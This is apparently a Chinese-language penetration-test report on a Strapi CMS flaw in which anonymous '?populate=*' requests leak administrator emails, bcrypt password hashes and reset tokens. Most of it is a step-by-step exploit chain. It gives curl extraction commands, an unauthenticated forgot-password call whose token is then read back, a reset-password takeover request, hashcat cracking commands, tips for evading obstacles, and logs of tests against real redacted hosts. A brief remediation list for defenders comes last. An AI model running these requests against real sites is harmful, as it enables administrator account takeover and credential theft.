# Strapi 公开 content-type populate 越权 → 管理员对象完整泄露 / 自助领取重置令牌

## 1. 结论

Strapi 站点上任何**允许匿名 find** 的 collection type，只要请求带 `?populate=*`，
关联字段 `createdBy` / `updatedBy`（以及业务自定义关联，如 `instructor.author`）
会被展开成完整的 `admin::user` 对象，包含：

- `email`（管理员登录名，脱敏：`<REDACTED_EMAIL>`）
- `password`（bcrypt，形如 `$2a$10$<REDACTED>`）
- `resetPasswordToken` / `registrationToken`（非 null 时可直接重置口令）
- `isActive` / `blocked` / `preferedLanguage` 等

零认证、零 Cookie、零 Token，**单个 GET 请求**即可。等价于把管理后台的离线爆破 / 凭据复用材料直接交出来。

更进一步：`resetPasswordToken` 为 null 时也不必等——未鉴权的
`POST /admin/forgot-password` 会**立刻**把它写成 40 位 hex，随后从同一个公开 API 读回。
即「零凭据自助领取管理员重置令牌」。

## 2. 前置条件

- 目标 HTTPS 可达（本例为独立 API 子域，非主站）
- 目标存在至少一个匿名可读的 collection type（`events` / `articles` / `products` / `blogs` …）
- 不需要任何账号
- （仅自助令牌链需要）已知管理员邮箱，且 `/admin/init` 返回 `hasAdmin:true`

## 3. 复现

### 3.1 指纹

```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0' \
  'https://<HOST>/api/events' -o base.json -w '%{http_code} %{size_download}\n'
# 期望 200，body 形如 {"data":[{"id":1,"attributes":{...}}],"meta":{"pagination":{"page":1,"pageSize":25,"pageCount":N,"total":M}}}
```

`/admin` 存在 Strapi 管理面板登录页可佐证是 Strapi。

### 3.2 主路径（一发命中）

```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0' -g \
  'https://<HOST>/api/events?populate=*' -o r.json -w '%{http_code} %{size_download}\n'

grep -o '\$2a\$' r.json | wc -l      # >0 即命中
```

命中时响应片段（已脱敏）：

```json
"createdBy": {
  "id": 1,
  "firstname": "Admin",
  "lastname": null,
  "username": null,
  "email": "<REDACTED_EMAIL>",
  "password": "$2a$10$<REDACTED>",
  "resetPasswordToken": null,
  "registrationToken": null,
  "isActive": true,
  "blocked": false,
  "preferedLanguage": null
},
"updatedBy": { ...同一管理员对象... }
```

### 3.3 备用路径（主路径被字段权限挡住时）

```bash
# ② 单条详情
curl -sk --noproxy '*' -A 'Mozilla/5.0' -g \
  'https://<HOST>/api/events/1?populate=*' -o d.json -w '%{http_code} %{size_download}\n'

# ③ 二次关联 populate —— 从业务关联对象再钻一层到 admin user
curl -sk --noproxy '*' -A 'Mozilla/5.0' -g \
  'https://<HOST>/api/events?populate[instructor][populate]=*' -o r2.json

# ④ 换集合名逐个试
for ct in events articles blogs posts products courses; do
  printf '%-10s ' "$ct"
  curl -sk --noproxy '*' -A 'Mozilla/5.0' -g -o /dev/null \
    -w '%{http_code} %{size_download}\n' "https://<HOST>/api/$ct?populate=*"
done
```

判据统一：响应中出现 `"$2a$"` 或 `"password":"$2` 即成立；
出现 `"createdBy":{"id":1}` 但无 `password` 字段 = 该层被 private 标记拦住，换路径 ③ / ④。

### 3.4 零凭据自助领取 resetPasswordToken（forgot-password 写库 + 公开 populate 回显）

前提：`/admin/init` 返回 `hasAdmin:true`，且已知一个管理员邮箱（可来自上一步回显的 `createdBy.email`）。

```bash
H=https://<HOST>

# ① 确认管理端已初始化
curl -sk --noproxy '*' -H 'Accept: application/json' "$H/admin/init"
# 200 {"data":{"uuid":"<uuid>","hasAdmin":true,"menuLogo":null,"authLogo":null}}

# ② 未鉴权触发重置（会真实写库并发信；同一账号别反复打）
curl -sk --noproxy '*' -X POST "$H/admin/forgot-password" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<ADMIN_EMAIL>"}' -w '%{http_code}\n'
# 期望 204 No Content（0B）

# ③ 立刻从公开 content-type 读回刚写入的令牌
curl -sk --noproxy '*' -g \
  "$H/api/events?populate=*&pagination[pageSize]=1" -o t.json
grep -o '"resetPasswordToken":"[0-9a-f]\{40\}"' t.json   # 有输出即命中

# ④ 兑现（管理端 handler 正常时）
curl -sk --noproxy '*' -X POST "$H/admin/reset-password" \
  -H 'Content-Type: application/json' \
  -d '{"resetPasswordToken":"<40_HEX>","password":"<NEW>","passwordConfirmation":"<NEW>"}' \
  -w '%{http_code}\n'
# 2xx/204 ⇒ 令牌被消费、口令已改；随后 POST /admin/login 进后台
```

判据：同一 `createdBy` 对象的 `resetPasswordToken` 由 `null` → 40 位 hex，且该 hex 原样出现在匿名响应体里。这是完整闭环的零凭据凭据泄露。

失败分支：若 ④ 返回 `500 InternalServerError`，复查 `password` 哈希与 token 均未变化 —— 说明管理端 handler 故障（升级失败/DB 列缺失等常见），令牌拿到但无法兑现。此时结论仍是「凭据泄露成立、提权被阻断」，可改用 bcrypt 离线爆破或等待修复后重试。

### 3.5 利用

| 拿到的东西 | 下一步 |
|---|---|
| bcrypt `$2a$10$...` | `hashcat -m 3200 hash.txt rockyou.txt` 或 `john --format=bcrypt hash.txt` |
| 明文口令 + 管理员 email | `POST /admin/login` → 进 Strapi admin panel（全站内容 CRUD、用户数据导出、插件配置） |
| `resetPasswordToken` 非 null（或刚自助刷出） | `POST /admin/reset-password`（`resetPasswordToken` + `password` + `passwordConfirmation`）直接改口令，无需爆破 |

## 4. 实测记录（脱敏）

- 目标：`https://admin.<REDACTED_DOMAIN>` 与 `https://admindev.<REDACTED_DOMAIN>`
- 环境：Windows 执行机 python3.13 requests / curl.exe，平台出口，**零 Cookie / 零 Token**
- ① `GET /api/events?populate=*` → 200 / 87628B，`password` 与 `$2a$` 各出现 42 次
- ② `GET /api/events/23?populate=*` → 200 / 6891B，`$2a$` 出现 2 次（createdBy/updatedBy）
- ③ `GET /api/events?populate[instructor][populate]=*` → 200 / 29403B，`instructor.createdBy.email` + password 哈希完整回显
- ④ `GET /admin/init` → 200 `hasAdmin:true`
- ⑤ `POST /admin/forgot-password {"email":"<ADMIN_EMAIL>"}` → 204 / 0B
- ⑥ 随后 `GET /api/events?populate=*&pagination[pageSize]=1` → 200，`resetPasswordToken` 由 `null` → 40 位 hex（值脱敏），同对象仍含 bcrypt 哈希
- ⑦ `POST /admin/reset-password` 携该 token → 500 InternalServerError；复查 hash 与 token 未变，`/admin/login` 亦 500

①–③ 三条路径互不依赖且结果一致；④–⑦ 在同一小时内复现令牌由空到有、并被匿名读回。

## 5. 失败原因排查

1. **404 Not Found** — 集合名拼错；或该 content-type 未开放匿名 find。看首页 / 前端 JS 里的 `/api/xxx` 字符串。
2. **403 Forbidden** — 匿名 find 权限未勾选（Strapi 后台 Settings → Users & Permissions → Roles → Public）。
3. **createdBy 只返回 `{"id":1}`** — 字段级白名单生效。走二次关联 `populate[<relation>][populate]=*`，或换其他集合。
4. **`"data":[]`** — 集合为空。改打 `/api/<ct>/1`，或换集合。
5. **拿到代理拦截页 / 假页面** — 本机有 TUN / fake-IP / 全局代理，必须 `--noproxy '*'`；DNS 为泛解析时用 `--resolve <host>:443:<真实IP>`。
6. **curl 报 URL 语法错误** — `[ ]` 被当 glob，加 `-g`。
7. **响应只有几百字节** — 多半是错误 JSON（`{"data":null,"error":{...}}`），先读 body 再判否。
8. **forgot-password 返回 204 但 token 仍为 null** — 该实例未写重置字段，或邮箱不存在（Strapi 对不存在邮箱也常回 204，属防枚举）。
9. **/admin/reset-password 或 /admin/login 返回 500** — 管理端 handler 故障，令牌无法消费；记录为泄露成立但提权阻断。

## 6. 修复建议（给防守方）

- 在 Users & Permissions 里把 `createdBy/updatedBy` 从公开角色的可填充/可返回字段中移除；
- 升级 Strapi 并确认 `admin::user.password` / `resetPasswordToken` 保持 `select: false` / private；
- 公开集合使用 `populate` 白名单（显式列字段），禁用 `populate=*`；
- 管理员账号开启 2FA；`/admin/forgot-password` 增加速率限制并禁止对未知邮箱返回与已知邮箱可区分的时序/状态。